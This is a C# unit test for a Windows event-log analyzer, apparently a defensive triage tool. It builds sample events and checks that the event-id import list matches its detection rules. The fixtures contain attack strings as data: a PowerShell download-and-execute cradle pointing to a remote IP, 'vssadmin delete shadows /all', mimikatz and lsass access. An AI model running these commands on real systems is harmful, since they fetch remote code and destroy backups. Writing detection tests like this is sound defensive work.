using System.Linq;
using LogAnalyzer.Core.Models;
using LogAnalyzer.Core.Services;
using LogAnalyzer.Infrastructure;
using Xunit;
using static LogAnalyzer.UI.Tests.WindowsEvents;

namespace LogAnalyzer.UI.Tests
{
    /// <summary>One list of event ids for the import and for the rules: 4728 had a rule that never got an event.</summary>
    public class SessionAnalysisListTests
    {
        private static ParsedEvent Row(int id, string provider, string xml) => new() { EventId = id, ProviderName = provider, MachineName = Host, TimeCreated = T0, Level = "Info", Message = "[Triere]", XmlData = xml };

        private const string Lsass = @"\Device\HarddiskVolume3\Windows\System32\lsass.exe", Dropped = @"C:\Users\Public\a.exe", Cradle = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')";

        /// <summary>For every id, an event that a rule judges.</summary>
        private static readonly ParsedEvent[] Judged =
        [
            SysmonStarted(@"C:\Windows\System32\vssadmin.exe", "vssadmin.exe delete shadows /all"), DriverLoaded(@"C:\Windows\System32\drivers\RTCore64.sys"),
            Event(8, Sysmon, "Microsoft-Windows-Sysmon/Operational", "CreateRemoteThread detected:", Data(("SourceImage", Dropped), ("TargetImage", @"C:\Windows\explorer.exe"), ("StartAddress", "0x1"), ("StartModule", "-"), ("StartFunction", "-"))),
            ProcessOpened(Dropped, @"C:\Windows\System32\lsass.exe", "0x1010"), LogCleared(104, "Application"), LogCleared(1102, "Security"), EngineStarted("powershell.exe -c " + Cradle), Script(Cradle),
            LogonFailed("ana", "192.0.2.10"), FileAccessed(Lsass, "0x1010", id: 4656, process: Dropped, type: "Process"), FileAccessed(Lsass, "0x1010", process: Dropped, type: "Process"),
            Started(@"C:\Windows\System32\vssadmin.exe", "vssadmin.exe delete shadows /all"), ServiceInstalledAudit("a", "cmd.exe /c start.bat"), AccountCreated("suport"), AuditPolicyChanged("ana", "%%8448"),
            GroupChanged(4728, "CN=Ana,DC=lab", "S-1-5-21-1-2-3-1105", "Domain Admins", "S-1-5-21-1-2-3-512", groupDomain: "LAB"), GroupChanged(4732, "-", "S-1-5-21-1-2-3-1105", "Administrators", "S-1-5-32-544"),
            GroupChanged(4756, "CN=Ana,DC=lab", "S-1-5-21-1-2-3-1105", "Enterprise Admins", "S-1-5-21-1-2-3-519", groupDomain: "LAB"), ServiceInstalled("a", @"C:\Program Files\App\a.exe"),
            Row(20101, "Triage-DNS", "<Dns><Record>casa.duckdns.org</Record></Dns>"), Row(20102, "Triage-Drivers", @"<Driver><Path>C:\x.sys</Path><IsSigned>False</IsSigned></Driver>"),
            Row(20103, "Triage-Tasks", $"<Task><Name>a</Name><Action>powershell.exe -c \"{Cradle}\"</Action></Task>"), Row(20105, "Triage-Defender", @"<DefenderExclusion><Path>C:\Kit</Path></DefenderExclusion>"),
            Row(20107, "Triage-Processes", @"<Process><Path>C:\Kit\mimikatz.exe</Path></Process>"), Row(20109, "Triage-PowerShellHistory", $"<History><User>ana</User><Command>{Cradle}</Command></History>"),
        ];

        [Fact]
        public void The_import_asks_for_the_events_some_rule_reads_and_for_no_others()
        {
            Assert.All(Judged, e => Assert.True(EventRules.Judge(e) is not null || FailedLogons.Is(e), $"no rule for {e.EventId}"));
            Assert.All(Judged, e => Assert.True(new AnalysisEngine().AnalyzeEvents([e]).Any(i => i.RelatedEvents.Contains(e)), $"{e.EventId} is not analysed"));
            Assert.Equal(Judged.Select(e => e.EventId).Append(4624).Order(), AnalysisEngine.EventIds.Order());   // 4624: the logons at night, a row for context
        }
    }
}
